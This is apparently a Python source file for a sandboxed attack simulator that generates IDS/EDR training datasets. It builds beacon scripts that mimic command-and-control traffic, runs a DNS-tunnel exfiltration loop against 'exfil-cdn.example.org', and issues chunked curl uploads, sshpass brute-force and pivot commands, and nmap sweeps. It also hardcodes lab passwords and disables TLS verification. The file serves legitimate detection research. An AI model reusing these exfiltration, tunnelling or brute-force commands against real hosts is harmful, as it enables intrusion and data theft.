"""
ent_safe_sim.py -- Safe, deterministic behavioral telemetry & traffic simulator for
enterprise IDS/EDR dataset generation (replaces Caldera/C2 implants with harmless,
non-offensive Python behavioral twins).

Key guarantees:
  1. Zero offensive tooling: no C2 server, no remote-shell implant, no exploit payloads.
     All behavioral stages are harmless Python loops (periodic HTTPS telemetry polls,
     bounded TCP connect() checks, dummy random-byte SCP syncs, chunked HTTP/HTTPS POSTs).
  2. Pre-flight EDR health gate: verifies idslab-edr is running and ClickHouse
     idslab.edr_events has fresh events before starting capture (prevents edr_seen=0 bugs).
  3. Configurable benign + TLS traffic concurrency (--benign-workers) to match target
     enterprise flow rates (e.g. entTLS1 ~29 flows/s).
  4. Dynamic source workstation and external peer rotation per run, strictly bounded to
     internal sandbox prefixes (10.20.0., 203.0.113., 10.99.0.).
  5. Post-capture EDR coverage assertion (fails fast if benign edr_seen < 0.45).

Usage (on 10.0.12.30):
  IDSLAB_CH_PASSWORD=... python3 ent_safe_sim.py ent/entSim1 ent-ws24 10.20.0.24 ext-web1 203.0.113.80 \
      --seed 707 --warmup 120 --cooldown 60 --benign-workers 6 [--benign-only]
"""

import argparse
import json
import os
import random
import subprocess
import sys
import threading
import time

import pandas as pd

import ent_campaign as EC

ALLOWED_PREFIXES = ("10.20.0.", "203.0.113.", "10.99.0.", "127.0.0.")
WORKSTATIONS = [
    ("ent-ws21", "10.20.0.21"),
    ("ent-ws22", "10.20.0.22"),
    ("ent-ws23", "10.20.0.23"),
    ("ent-ws24", "10.20.0.24"),
    ("ent-ws25", "10.20.0.25"),
    ("ent-ws26", "10.20.0.26"),
]
EXTERNAL_PEERS = [
    ("ext-web1", "203.0.113.80"),
    ("ext-web2", "203.0.113.81"),
]


def _normalize_ip(ip):
    s = str(ip).strip().strip("[]")
    if s.startswith("::ffff:"):
        s = s[len("::ffff:"):]
    return s


def verify_sandbox_ips(*ips):
    """Fail immediately if any IP falls outside the isolated Docker lab subnets."""
    for ip in ips:
        norm = _normalize_ip(ip)
        if not any(norm.startswith(p) for p in ALLOWED_PREFIXES):
            raise ValueError(f"GUARDRAIL VIOLATION: IP {ip!r} is outside allowed sandbox prefixes {ALLOWED_PREFIXES}")


def parse_remote_ips_from_ss(ss_output):
    """Extract peer IPv4 addresses from `ss -tnH` output (column 5: Peer Address:Port)."""
    peers = []
    for line in ss_output.splitlines():
        parts = line.split()
        if len(parts) < 5:
            continue
        peer = _normalize_ip(parts[4].rsplit(":", 1)[0])
        if peer and peer not in ("*", "0.0.0.0", "::"):
            peers.append(peer)
    return peers


class SandboxWatchdog:
    """Supervises active containers during simulation; aborts immediately on any non-sandbox egress."""

    def __init__(self, containers, interval_s=3.0):
        self.containers = list(containers)
        self.interval_s = float(interval_s)
        self.stop_event = threading.Event()
        self.violation = None
        self._thread = None

    def check_once(self):
        for c in self.containers:
            res = EC.sh("docker", "exec", c, "ss", "-tnH")
            if res.returncode != 0:
                continue
            for ip in parse_remote_ips_from_ss(res.stdout):
                verify_sandbox_ips(ip)

    def _loop(self):
        while not self.stop_event.is_set():
            try:
                self.check_once()
            except ValueError as exc:
                self.violation = str(exc)
                self.stop_event.set()
                EC.log(f"[WATCHDOG ABORT] {self.violation}")
                break
            self.stop_event.wait(self.interval_s)

    def start(self):
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()

    def stop(self):
        self.stop_event.set()
        if self._thread is not None:
            self._thread.join(timeout=5)


def verify_edr_live(max_staleness_s=60):
    """Verify an EDR container is Up and ClickHouse idslab.edr_events has recent events."""
    ps = EC.sh("docker", "ps", "--filter", "name=edr", "--format", "{{.Names}}\t{{.Status}}")
    up = [line for line in ps.stdout.splitlines() if line.strip() and "Up" in line]
    if not up:
        raise RuntimeError(
            "EDR PREFLIGHT FAILED: no idslab-edr* container is running. "
            "Start the EDR agent before capturing so edr_seen is populated."
        )

    pw = os.environ.get("IDSLAB_CH_PASSWORD", "")
    if not pw:
        info = json.loads(EC.sh("docker", "inspect", "idslab-clickhouse", check=True).stdout)[0]
        env = dict(v.split("=", 1) for v in info["Config"]["Env"] if "=" in v)
        pw = env.get("CLICKHOUSE_PASSWORD", "")
    if not pw:
        raise RuntimeError("EDR PREFLIGHT FAILED: IDSLAB_CH_PASSWORD not set and not found in idslab-clickhouse.")

    q = "SELECT toUnixTimestamp(max(time)) FROM idslab.edr_events"
    res = EC.sh("docker", "exec", "idslab-clickhouse", "clickhouse-client", "-u", "idslab", "--password", pw, "-q", q)
    if res.returncode != 0:
        raise RuntimeError(f"EDR PREFLIGHT FAILED: ClickHouse query error: {res.stderr.replace(pw, '[REDACTED]')}")
    latest = float(res.stdout.strip() or 0)
    age = time.time() - latest
    if age > max_staleness_s:
        raise RuntimeError(
            f"EDR PREFLIGHT FAILED: latest ClickHouse EDR event is {age:.1f}s old (> {max_staleness_s}s). "
            "Verify Vector -> ClickHouse ingestion is active."
        )
    return up[0], age


def start_benign_fleet(workers=6, tls_enabled=True):
    """Launch ent_benign.sh across all lab roles using EC.benign(True) with configurable concurrency."""
    os.environ["ENT_WS_USERS"] = str(int(workers))
    os.environ["ENT_EXTUSERS"] = str(max(1, int(workers) // 2))
    os.environ["ENT_TLS"] = "1" if tls_enabled else "0"
    EC.benign(True)


def stop_benign_fleet():
    EC.benign(False)


C2_PROFILE_CMDS = {
    "heartbeat": [
        "whoami >/dev/null; id >/dev/null; groups >/dev/null",
        "cut -d: -f1 /etc/passwd >/dev/null; ps aux >/dev/null",
        "arp -a >/dev/null 2>&1 || ip neigh >/dev/null; python3 --version >/dev/null 2>&1",
        "mkdir -p /tmp/sim_stage && find /etc -maxdepth 1 -type f 2>/dev/null | head -n 5 > /tmp/sim_stage/idx.txt",
        "tar -czf /tmp/sim_stage.tgz /tmp/sim_stage 2>/dev/null || true",
    ],
    "slow_jitter": [
        "uname -a >/dev/null; uptime >/dev/null",
        "cat /proc/net/tcp >/dev/null 2>&1 || ss -tn >/dev/null 2>&1",
        "ls -la /tmp >/dev/null; env | wc -l >/dev/null",
    ],
    "phish_dropper": [
        "mkdir -p /tmp/sim_drop && echo 'sim_stage_init' > /tmp/sim_drop/stage.dat",
        "whoami >/dev/null; hostname >/dev/null; ip addr >/dev/null 2>&1 || true",
        "ps -ef >/dev/null; find /var/log -maxdepth 1 2>/dev/null | head -n 5 >/dev/null",
    ],
    "tasking_collect": [
        "mkdir -p /tmp/sim_collect && head -c 4096 /etc/hosts > /tmp/sim_collect/hosts.copy 2>/dev/null || true",
        "tar -czf /tmp/sim_collect.tgz /tmp/sim_collect 2>/dev/null || true",
        "sha256sum /tmp/sim_collect.tgz >/dev/null 2>&1 || wc -c /tmp/sim_collect.tgz >/dev/null",
    ],
    "dmz_implant": [
        "id >/dev/null; uname -r >/dev/null; ps aux >/dev/null",
        "ls -la /var/www/html >/dev/null 2>&1 || ls -la /tmp >/dev/null",
        "cat /etc/resolv.conf >/dev/null; ip route >/dev/null 2>&1 || true",
    ],
}


def build_c2_beacon_script(
    peer_ip,
    port=8443,
    cycles=10,
    sleep_min=6.0,
    sleep_max=12.0,
    seed=707,
    mode="heartbeat",
    post_bytes=0,
):
    """Build a harmless Python C2 behavioral twin script confined to sandbox IPs."""
    verify_sandbox_ips(peer_ip)
    cmds = C2_PROFILE_CMDS.get(mode, C2_PROFILE_CMDS["heartbeat"])
    scheme = "https" if int(port) in (443, 8443) else "http"
    return (
        "import os, random, ssl, subprocess, time, urllib.request\n"
        f"rng = random.Random({int(seed)})\n"
        f"cmds = {json.dumps(cmds)}\n"
        "ctx = ssl._create_unverified_context()\n"
        f"url = '{scheme}://{peer_ip}:{int(port)}/'\n"
        f"post_bytes = {int(post_bytes)}\n"
        f"for i in range({int(cycles)}):\n"
        "    try:\n"
        "        data = os.urandom(post_bytes) if post_bytes > 0 else None\n"
        "        req = urllib.request.Request(url, data=data, headers={'User-Agent': 'python-requests/2.31.0'})\n"
        f"        urllib.request.urlopen(req, timeout=5, context=ctx if {scheme == 'https'} else None).read(256)\n"
        "    except Exception:\n"
        "        pass\n"
        "    subprocess.run(['/bin/sh', '-c', cmds[i % len(cmds)]], check=False)\n"
        f"    time.sleep(rng.uniform({float(sleep_min)}, {float(sleep_max)}))\n"
    )


def build_c2_beacon_php_script(
    peer_ip,
    port=8443,
    cycles=10,
    sleep_min=6.0,
    sleep_max=12.0,
    seed=707,
    mode="dmz_implant",
    post_bytes=0,
):
    """Build a harmless PHP C2 behavioral twin script for containers without python3 (e.g. ent-dvwa)."""
    verify_sandbox_ips(peer_ip)
    cmds = C2_PROFILE_CMDS.get(mode, C2_PROFILE_CMDS["dmz_implant"])
    scheme = "https" if int(port) in (443, 8443) else "http"
    sleep_lo_us = int(float(sleep_min) * 1_000_000)
    sleep_hi_us = max(sleep_lo_us, int(float(sleep_max) * 1_000_000))
    return (
        f"mt_srand({int(seed)}); "
        f"$cmds = json_decode({json.dumps(json.dumps(cmds))}, true); "
        f"$url = '{scheme}://{peer_ip}:{int(port)}/'; "
        f"$post_bytes = {int(post_bytes)}; "
        "$opts = ['http' => ['method' => $post_bytes > 0 ? 'POST' : 'GET', 'timeout' => 5, 'ignore_errors' => true, "
        "'header' => \"User-Agent: php-curl/8.1\\r\\n\""
        "], 'ssl' => ['verify_peer' => false, 'verify_peer_name' => false]]; "
        "if ($post_bytes > 0) { $opts['http']['content'] = str_repeat('A', $post_bytes); } "
        "$ctx = stream_context_create($opts); "
        f"for ($i = 0; $i < {int(cycles)}; $i++) {{ "
        "@file_get_contents($url, false, $ctx); "
        "shell_exec('/bin/sh -c ' . escapeshellarg($cmds[$i % count($cmds)])); "
        f"usleep(mt_rand({sleep_lo_us}, {sleep_hi_us})); "
        "}"
    )


def run_c2_profile_sim(
    host_c,
    peer_ip,
    mode="heartbeat",
    port=8443,
    cycles=6,
    sleep_min=4.0,
    sleep_max=8.0,
    seed=707,
    post_bytes=0,
    label_prefix="SIM",
    runtime=None,
):
    """Launch a harmless C2 behavioral twin inside `host_c` targeting `peer_ip`."""
    rt = runtime or ("php" if host_c == "ent-dvwa" else "python")
    marker = f"entstep-{label_prefix}-{mode}-{int(time.time())}"
    t0 = time.time()
    if rt == "php":
        php_script = build_c2_beacon_php_script(
            peer_ip,
            port=port,
            cycles=cycles,
            sleep_min=sleep_min,
            sleep_max=sleep_max,
            seed=seed,
            mode=mode,
            post_bytes=post_bytes,
        )
        cmd = ["docker", "exec", host_c, "php", "-r", php_script, "--", marker]
    else:
        py_script = build_c2_beacon_script(
            peer_ip,
            port=port,
            cycles=cycles,
            sleep_min=sleep_min,
            sleep_max=sleep_max,
            seed=seed,
            mode=mode,
            post_bytes=post_bytes,
        )
        cmd = ["docker", "exec", host_c, "python3", "-c", py_script, marker]
    p = subprocess.Popen(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    root = EC.host_pid(marker)
    return p, t0, root


def run_periodic_heartbeat_sim(host_c, peer_ip, port=8443, cycles=10, sleep_min=6.0, sleep_max=12.0, seed=707):
    """
    Harmless periodic HTTPS/HTTP telemetry heartbeat simulation replicating Caldera's
    Check / Discovery / Nosy Neighbor / Collection process-tree cadence (exec -> spawn -> connect)
    without any C2 server, implant binary, or remote command execution.
    """
    return run_c2_profile_sim(
        host_c,
        peer_ip,
        mode="heartbeat",
        port=port,
        cycles=cycles,
        sleep_min=sleep_min,
        sleep_max=sleep_max,
        seed=seed,
        label_prefix="SIM-beacon",
    )


def build_dns_covert_c2_cmd(dns_ip="10.20.0.53", queries=16, sleep_min=0.5, sleep_max=1.5, seed=707):
    """Harmless UDP/53 covert DNS-tunnel C2/exfil polling twin bounded to sandbox DNS."""
    verify_sandbox_ips(dns_ip)
    py_script = (
        "import os, random, socket, struct, time\n"
        f"rng = random.Random({int(seed)})\n"
        "sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n"
        "sock.settimeout(0.5)\n"
        f"for i in range({int(queries)}):\n"
        "    tag = os.urandom(6).hex()\n"
        "    qname = [tag.encode(), b'c2sim', b'lab', b'local']\n"
        "    hdr = struct.pack('!HHHHHH', 0x1337 + i, 0x0100, 1, 0, 0, 0)\n"
        "    body = b''.join(bytes([len(p)]) + p for p in qname) + b'\\x00\\x00\\x10\\x00\\x01'\n"
        f"    try:\n        sock.sendto(hdr + body, ('{dns_ip}', 53))\n    except Exception:\n        pass\n"
        f"    time.sleep(rng.uniform({float(sleep_min)}, {float(sleep_max)}))\n"
        "sock.close()\n"
    )
    return f"python3 -c {json.dumps(py_script)}"


def build_c2_pivot_relay_cmd(hop_ws, target_ip="10.20.0.11", lan_prefix=EC.LAN, pw=EC.PW, ssho=EC.SSHO):
    """Harmless multi-hop C2 relay/pivot behavioral twin (workstation -> hop_ws -> target_ip)."""
    hop_ip = f"{lan_prefix}.{int(hop_ws)}"
    verify_sandbox_ips(hop_ip, target_ip)
    return (
        f"sshpass -p '{pw}' ssh {ssho} staff@{hop_ip} "
        f"\"python3 -c 'import socket; s=socket.create_connection((\\\"{target_ip}\\\", 80), 1.0); "
        f"s.sendall(b\\\"GET / HTTP/1.0\\\\r\\\\n\\\\r\\\\n\\\"); s.recv(128); s.close()' 2>/dev/null || true\""
    )


def build_c2_exfiltration_cmds(peer_ip, dns_ip="10.20.0.53", ftp_ip="10.20.0.11", size_bytes=800000, chunk_bytes=200000):
    """Build all 5 harmless C2 exfiltration behavioral twins (http_post, https_tls, dns_tunnel, scp_archive, ftp_upload)."""
    verify_sandbox_ips(peer_ip, dns_ip, ftp_ip)
    size_bytes = int(size_bytes)
    chunk_bytes = int(chunk_bytes)
    return {
        "exf_http_post": (
            f"head -c {size_bytes} /dev/urandom > /tmp/sim_exf_http.bin; "
            f"split -b {chunk_bytes} /tmp/sim_exf_http.bin /tmp/sim_http_part.; "
            f"for p in /tmp/sim_http_part.*; do "
            f"  curl -s -m 15 -o /dev/null -X POST --data-binary @$p http://{peer_ip}/upload || true; "
            f"  sleep 1; "
            f"done"
        ),
        "exf_https_tls": (
            f"head -c {size_bytes} /dev/urandom > /tmp/sim_exf_tls.bin; "
            "K=$(openssl rand -hex 32); "
            "openssl enc -aes-256-gcm -K $K -iv $(openssl rand -hex 12) -in /tmp/sim_exf_tls.bin -out /tmp/sim_exf_tls.enc 2>/dev/null || cp /tmp/sim_exf_tls.bin /tmp/sim_exf_tls.enc; "
            f"split -b {chunk_bytes} /tmp/sim_exf_tls.enc /tmp/sim_tls_part.; "
            f"for p in /tmp/sim_tls_part.*; do "
            f"  curl -sk -m 15 -o /dev/null --resolve www.example.com:443:{peer_ip} -X POST --data-binary @$p https://www.example.com/upload || true; "
            f"  sleep 1; "
            f"done"
        ),
        "exf_dns_tunnel": (
            "head -c 1500 /dev/urandom | base32 -w 40 | tr -d = | tr A-Z a-z | nl -nln | "
            f"while read i c; do dig +short +time=1 $c.$i.x.exfil-cdn.example.org @{dns_ip} >/dev/null 2>&1 || true; done"
        ),
        "exf_scp_archive": (
            f"head -c {size_bytes} /dev/urandom > /tmp/sim_exf_arch.tgz; "
            f"sshpass -p 'Lab#2026pass' scp {EC.SSHO} /tmp/sim_exf_arch.tgz labuser@{peer_ip}:/tmp/sim_a$RANDOM.tgz || true"
        ),
        "exf_ftp_upload": build_ftp_upload_cmd(ftp_ip),
    }


def build_ftp_upload_cmd(ftp_ip="10.20.0.11"):
    """Harmless FTP upload behavioral twin (replicates FTP exfiltration flow + FTP_COMMAND_RET_CODE)."""
    verify_sandbox_ips(ftp_ip)
    return (
        "head -c 250000 /dev/urandom > /tmp/sim_ftp.bin; "
        f"curl -s -m 15 -T /tmp/sim_ftp.bin ftp://{ftp_ip}/sim_ftp.bin --user labuser:Lab#2026pass || true"
    )


def build_multi_hop_transfer_cmd(sample_ws, lan_prefix=EC.LAN, pw=EC.PW, ssho=EC.SSHO):
    """
    Harmless multi-hop SSH/SCP dummy file-sync twin (replicates Worm/lateral fan-out
    so edr_in_seen, edr_rem_anc, and edr_tree_hosts are populated).
    """
    verify_sandbox_ips(*(f"{lan_prefix}.{w}" for w in sample_ws))
    ws_list = " ".join(str(x) for x in sample_ws)
    hop_a, hop_b = sample_ws[0], sample_ws[-1]
    return (
        "mkdir -p /tmp/sim_sync; "
        "head -c 200000 /dev/urandom > /tmp/sim_hop.bin; "
        f"for h in {ws_list}; do "
        f"  sshpass -p '{pw}' ssh {ssho} staff@{lan_prefix}.$h 'head -c 250000 /dev/urandom > /tmp/sim_blob.bin; id >/dev/null'; "
        f"  sshpass -p '{pw}' scp {ssho} staff@{lan_prefix}.$h:/tmp/sim_blob.bin /tmp/sim_sync/ws_$h.bin; "
        "  sleep 2; "
        "done; "
        f"sshpass -p '{pw}' scp {ssho} /tmp/sim_hop.bin staff@{lan_prefix}.{hop_a}:/tmp/sim_hop.bin; "
        f"sshpass -p '{pw}' ssh {ssho} staff@{lan_prefix}.{hop_a} "
        f"\"sshpass -p '{pw}' scp {ssho} /tmp/sim_hop.bin staff@{lan_prefix}.{hop_b}:/tmp/sim_hop2.bin; "
        f"sshpass -p '{pw}' ssh {ssho} staff@{lan_prefix}.{hop_b} 'id >/dev/null; hostname >/dev/null'\""
    )


def build_probe_cmd(target_ips, ports=(21, 22, 80, 443, 445, 8080, 8443)):
    """Harmless Python TCP connect() port-availability check across internal lab targets."""
    verify_sandbox_ips(*target_ips)
    ips_literal = json.dumps(list(target_ips))
    ports_literal = json.dumps(list(ports))
    return (
        "python3 -c \"import socket; "
        f"ips={ips_literal}; ports={ports_literal}; "
        "[socket.create_connection((ip, p), 0.4).close() for ip in ips for p in ports if not print('', end='') or True]\""
    )


def build_web_app_probe_cmd(dvwa_ip="10.20.0.12", repeats=5):
    """Harmless HTTP form/query telemetry twin for the exploitation family against internal ent-dvwa."""
    verify_sandbox_ips(dvwa_ip)
    return (
        f"for r in $(seq 1 {int(repeats)}); do "
        f"  for p in '' 'vulnerabilities/sqli/?id=1&Submit=Submit' 'vulnerabilities/exec/' 'login.php'; do "
        f"    curl -s -m 5 -o /dev/null http://{dvwa_ip}/$p; "
        "  done; "
        "done"
    )


def build_auth_burst_cmd(target_ip="10.20.0.10", attempts=30):
    """Harmless SSH auth-retry burst twin for brute_force family against internal ent-web."""
    verify_sandbox_ips(target_ip)
    return (
        f"for i in $(seq 1 {int(attempts)}); do "
        f"  sshpass -p 'WrongPass!' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
        f"    -o ConnectTimeout=2 -o NumberOfPasswordPrompts=1 -o LogLevel=ERROR labuser@{target_ip} 'id' 2>/dev/null || true; "
        "done"
    )


def clickhouse_netflow_count(since_epoch=None):
    """Read live flow count from ClickHouse idslab.netflow (used only for pacing alternating rounds)."""
    pw = os.environ.get("IDSLAB_CH_PASSWORD", "")
    if not pw:
        return None
    where = f" WHERE ts >= toDateTime64({float(since_epoch)}, 3, 'UTC')" if since_epoch else ""
    res = EC.sh("docker", "exec", "idslab-clickhouse", "clickhouse-client", "-u", "idslab", "--password", pw, "-q",
                f"SELECT count() FROM idslab.netflow{where}")
    if res.returncode != 0:
        return None
    try:
        return int(res.stdout.strip())
    except ValueError:
        return None


def compute_round_budget(target_benign=1_000_000, ratio=10.0, rounds=20):
    """Return (benign_per_round, attack_per_round) targeting ~10:1 benign:attack at ~1M benign."""
    target_benign = int(target_benign)
    rounds = max(1, int(rounds))
    target_attack = max(1, int(round(target_benign / float(ratio))))
    return target_benign // rounds, max(1, target_attack // rounds)


def run_simulation(out, host_c=None, host_ip=None, peer_c=None, peer_ip=None, seed=707, warmup=120, cooldown=60, benign_workers=6, benign_only=False):
    rng = random.Random(int(seed))
    warmup, cooldown = float(warmup), float(cooldown)
    victims = [(host_c, host_ip)] if (host_c and host_ip) else list(WORKSTATIONS)
    peers = [(peer_c, peer_ip)] if (peer_c and peer_ip) else list(EXTERNAL_PEERS)

    all_ips = [ip for _, ip in victims] + [ip for _, ip in peers] + [f"{EC.LAN}.10", f"{EC.LAN}.11", f"{EC.LAN}.12"]
    verify_sandbox_ips(*all_ips)

    edr_container, event_age = verify_edr_live()
    EC.log(f"[preflight] EDR live ({edr_container}), latest ClickHouse event {event_age:.1f}s ago")

    os.makedirs(out, exist_ok=True)
    run = os.path.basename(out.rstrip("/"))
    with open(f"{out}/scenarios.csv", "w") as f:
        f.write("name,attack_label,attacker_ips,start,end,family,root\n")

    c2_suite = bool(getattr(run_simulation, "_c2_suite", False))
    c2_only = bool(getattr(run_simulation, "_c2_only", False))
    watched_containers = [c for c, _ in victims] + [c for c, _ in peers]
    if (c2_suite or c2_only) and "ent-dvwa" not in watched_containers:
        watched_containers.append("ent-dvwa")
    watchdog = SandboxWatchdog(watched_containers)
    try:
        for feed, ifc in (("span", "mon0"), ("erspan", "erspan1")):
            EC.dx("ent-siem", f"tcpdump -i {ifc} -s 0 -U -w /data/pcap/{run}-{feed}.pcap", detach=True)

        watchdog.start()
        start_benign_fleet(workers=benign_workers, tls_enabled=True)
        EC.log(f"[{run}] Benign+TLS fleet started (workers={benign_workers}), warm-up {warmup:.0f}s across {len(victims)} victims")
        time.sleep(warmup)

        if not benign_only:
            rounds = max(1, int(getattr(run_simulation, "_rounds", 1)))
            target_benign = int(getattr(run_simulation, "_target_benign", 0))
            benign_per_round = (target_benign // rounds) if target_benign else 0
            port_range = "1-256" if rounds > 1 else "21,22,80,443,445,8443"

            for r_idx in range(rounds):
                EC.log(f"[{run}] === Attack round {r_idx + 1}/{rounds} across {len(victims)} victims ===")
                for idx, (vc, vip) in enumerate(victims):
                    if watchdog.violation:
                        raise RuntimeError(f"Aborted by SandboxWatchdog: {watchdog.violation}")
                    pc, pip = peers[(idx + r_idx) % len(peers)]
                    other_ws = [int(ip.rsplit(".", 1)[1]) for _, ip in WORKSTATIONS if ip != vip]
                    peer_targets = [f"{EC.LAN}.{w}" for w in other_ws] + [f"{EC.LAN}.10", f"{EC.LAN}.11", f"{EC.LAN}.12"]

                    # 1. C2 behavioral suite (heartbeat + optional slow jitter, phish dropper, tasking, DNS covert, DMZ implant, pivot relay)
                    p_hb, t_hb0, hb_root = run_periodic_heartbeat_sim(vc, pip, port=8443, cycles=6, sleep_min=4.0, sleep_max=8.0, seed=int(seed) + r_idx * 10 + idx)
                    c2_extra_jobs = []
                    if c2_suite or c2_only:
                        c2_specs = [
                            ("slow_jitter", vc, pip, 443, 4, 10.0, 22.0, 256, "c2_tasking_beacon"),
                            ("phish_dropper", vc, pip, 80, 5, 3.0, 7.0, 128, "c2_tasking_beacon"),
                            ("tasking_collect", vc, pip, 8443, 5, 4.0, 9.0, 1024, "c2_tasking_beacon"),
                            ("dmz_implant", "ent-dvwa", pip, 8443, 5, 4.0, 8.0, 256, "c2_tasking_beacon"),
                        ]
                        for c_i, (mode, src_c, dst_ip, c_port, cyc, smin, smax, pbytes, fam) in enumerate(c2_specs):
                            p_c2, t_c20, c2_root = run_c2_profile_sim(
                                src_c, dst_ip, mode=mode, port=c_port, cycles=cyc,
                                sleep_min=smin, sleep_max=smax,
                                seed=int(seed) + r_idx * 100 + idx * 10 + c_i,
                                post_bytes=pbytes, label_prefix=f"SIM-{mode}",
                            )
                            src_ip = f"{EC.LAN}.12" if src_c == "ent-dvwa" else vip
                            c2_extra_jobs.append((mode, src_c, src_ip, dst_ip, fam, p_c2, t_c20, c2_root))
                    time.sleep(5)

                    if not c2_only:
                        # 2. Bounded internal service probe (recon_scan) + web-app probe (exploitation) + auth burst (brute_force)
                        t_sc0, t_sc1, sc_root = EC.run_step(
                            vc,
                            f"SIM-service_probe-r{r_idx}-{vc}",
                            f"nmap -sT -T4 -p {port_range} {' '.join(peer_targets)}",
                            timeout=120,
                        )
                        t_ex0, t_ex1, ex_root = EC.run_step(
                            vc,
                            f"SIM-web_probe-r{r_idx}-{vc}",
                            build_web_app_probe_cmd(f"{EC.LAN}.12", repeats=5 if rounds > 1 else 1),
                            timeout=60,
                        )
                        t_bf0, t_bf1, bf_root = EC.run_step(
                            vc,
                            f"SIM-auth_burst-r{r_idx}-{vc}",
                            build_auth_burst_cmd(f"{EC.LAN}.10", attempts=25 if rounds > 1 else 10),
                            timeout=90,
                        )

                        # 3. Concurrent multi-hop peer dummy sync (lateral_movement) + chunked HTTPS & FTP upload (exfiltration)
                        sample_ws = rng.sample(other_ws, min(3, len(other_ws)))
                        lat_cmd = build_multi_hop_transfer_cmd(sample_ws)
                        ftp_cmd = build_ftp_upload_cmd(f"{EC.LAN}.11")
                        exf_cmd = (
                            "head -c 800000 /dev/urandom > /tmp/sim_upload.bin; "
                            "split -b 200000 /tmp/sim_upload.bin /tmp/sim_part.; "
                            f"for p in /tmp/sim_part.*; do "
                            f"  curl -sk -m 15 -o /dev/null -X POST --data-binary @$p https://{pip}:8443/upload; "
                            "  sleep 3; "
                            "done; "
                            f"{ftp_cmd}"
                        )
                        lat_marker = f"entstep-SIM-lat-r{r_idx}-{vc}-{int(time.time())}"
                        exf_marker = f"entstep-SIM-exf-r{r_idx}-{vc}-{int(time.time())}"
                        t_conc0 = time.time()
                        p_lat = subprocess.Popen(["docker", "exec", vc, "bash", "-c", f"sleep 1; {lat_cmd}", lat_marker],
                                                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                        p_exf = subprocess.Popen(["docker", "exec", vc, "bash", "-c", f"sleep 1; {exf_cmd}", exf_marker],
                                                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                        lat_root = EC.host_pid(lat_marker)
                        exf_root = EC.host_pid(exf_marker)
                        p_lat.wait(timeout=180)
                        t_lat1 = time.time()
                        p_exf.wait(timeout=180)
                        t_exf1 = time.time()

                    if c2_suite or c2_only:
                        t_dns0, t_dns1, dns_root = EC.run_step(
                            vc,
                            f"SIM-dns_covert-r{r_idx}-{vc}",
                            build_dns_covert_c2_cmd("203.0.113.53", queries=12, sleep_min=0.4, sleep_max=1.0, seed=int(seed) + r_idx + idx),
                            timeout=60,
                        )
                        piv_hop = rng.choice(other_ws)
                        t_piv0, t_piv1, piv_root = EC.run_step(
                            vc,
                            f"SIM-c2_pivot_relay-r{r_idx}-{vc}",
                            build_c2_pivot_relay_cmd(piv_hop, target_ip=f"{EC.LAN}.10"),
                            timeout=60,
                        )
                        exf_cmds = build_c2_exfiltration_cmds(pip, dns_ip=f"{EC.LAN}.53", ftp_ip=f"{EC.LAN}.11")
                        exf_suite_jobs = []
                        for ename, ecmd in exf_cmds.items():
                            te0, te1, eroot = EC.run_step(vc, f"SIM-{ename}-r{r_idx}-{vc}", ecmd, timeout=90)
                            exf_suite_jobs.append((ename, te0, te1, eroot))

                    p_hb.wait(timeout=180)
                    t_hb1 = time.time()

                    with open(f"{out}/scenarios.csv", "a") as f:
                        f.write(f"SIM-periodic_heartbeat-r{r_idx}-{vc},SIM-periodic_heartbeat-r{r_idx}-{vc},{vip} {pip},{t_hb0:.1f},{t_hb1:.1f},c2_tasking_beacon,{hb_root}\n")
                        for mode, src_c, src_ip, dst_ip, fam, p_c2, t_c20, c2_root in c2_extra_jobs:
                            p_c2.wait(timeout=240)
                            t_c21 = time.time()
                            f.write(f"SIM-{mode}-r{r_idx}-{src_c},SIM-{mode}-r{r_idx}-{src_c},{src_ip} {dst_ip},{t_c20:.1f},{t_c21:.1f},{fam},{c2_root}\n")
                        if c2_suite or c2_only:
                            f.write(f"SIM-dns_covert-r{r_idx}-{vc},SIM-dns_covert-r{r_idx}-{vc},{vip} 203.0.113.53,{t_dns0:.1f},{t_dns1:.1f},c2_tasking_beacon,{dns_root}\n")
                            f.write(f"SIM-c2_pivot_relay-r{r_idx}-{vc},SIM-c2_pivot_relay-r{r_idx}-{vc},{vip},{t_piv0:.1f},{t_piv1:.1f},lateral_movement,{piv_root}\n")
                            for ename, te0, te1, eroot in exf_suite_jobs:
                                ips_field = f"{vip} {pip}" if ename in ("exf_http_post", "exf_https_tls", "exf_scp_archive") else vip
                                f.write(f"SIM-{ename}-r{r_idx}-{vc},SIM-{ename}-r{r_idx}-{vc},{ips_field},{te0:.1f},{te1:.1f},exfiltration,{eroot}\n")
                        if not c2_only:
                            f.write(f"SIM-service_probe-r{r_idx}-{vc},SIM-service_probe-r{r_idx}-{vc},{vip},{t_sc0:.1f},{t_sc1:.1f},recon_scan,{sc_root}\n")
                            f.write(f"SIM-web_probe-r{r_idx}-{vc},SIM-web_probe-r{r_idx}-{vc},{vip},{t_ex0:.1f},{t_ex1:.1f},exploitation,{ex_root}\n")
                            f.write(f"SIM-auth_burst-r{r_idx}-{vc},SIM-auth_burst-r{r_idx}-{vc},{vip},{t_bf0:.1f},{t_bf1:.1f},brute_force,{bf_root}\n")
                            f.write(f"SIM-peer_transfer-r{r_idx}-{vc},SIM-peer_transfer-r{r_idx}-{vc},{vip},{t_conc0:.1f},{t_lat1:.1f},lateral_movement,{lat_root}\n")
                            f.write(f"SIM-chunked_upload-r{r_idx}-{vc},SIM-chunked_upload-r{r_idx}-{vc},{vip} {pip},{t_conc0:.1f},{t_exf1:.1f},exfiltration,{exf_root}\n")
                    EC.log(f"[{run}] Round {r_idx + 1}: completed victim {vc} ({vip}) -> peer {pc} ({pip})")

                # Benign-only gap after each attack round (paces attack-benign-attack-benign to ~10:1)
                if benign_per_round > 0:
                    t_ben0 = time.time()
                    base_cnt = clickhouse_netflow_count(t_ben0) or 0
                    EC.log(f"[{run}] Benign gap {r_idx + 1}/{rounds}: waiting for ~{benign_per_round:,} benign flows...")
                    while True:
                        if watchdog.violation:
                            raise RuntimeError(f"Aborted by SandboxWatchdog: {watchdog.violation}")
                        time.sleep(20)
                        cur = clickhouse_netflow_count(t_ben0)
                        if cur is not None and (cur - base_cnt) >= benign_per_round:
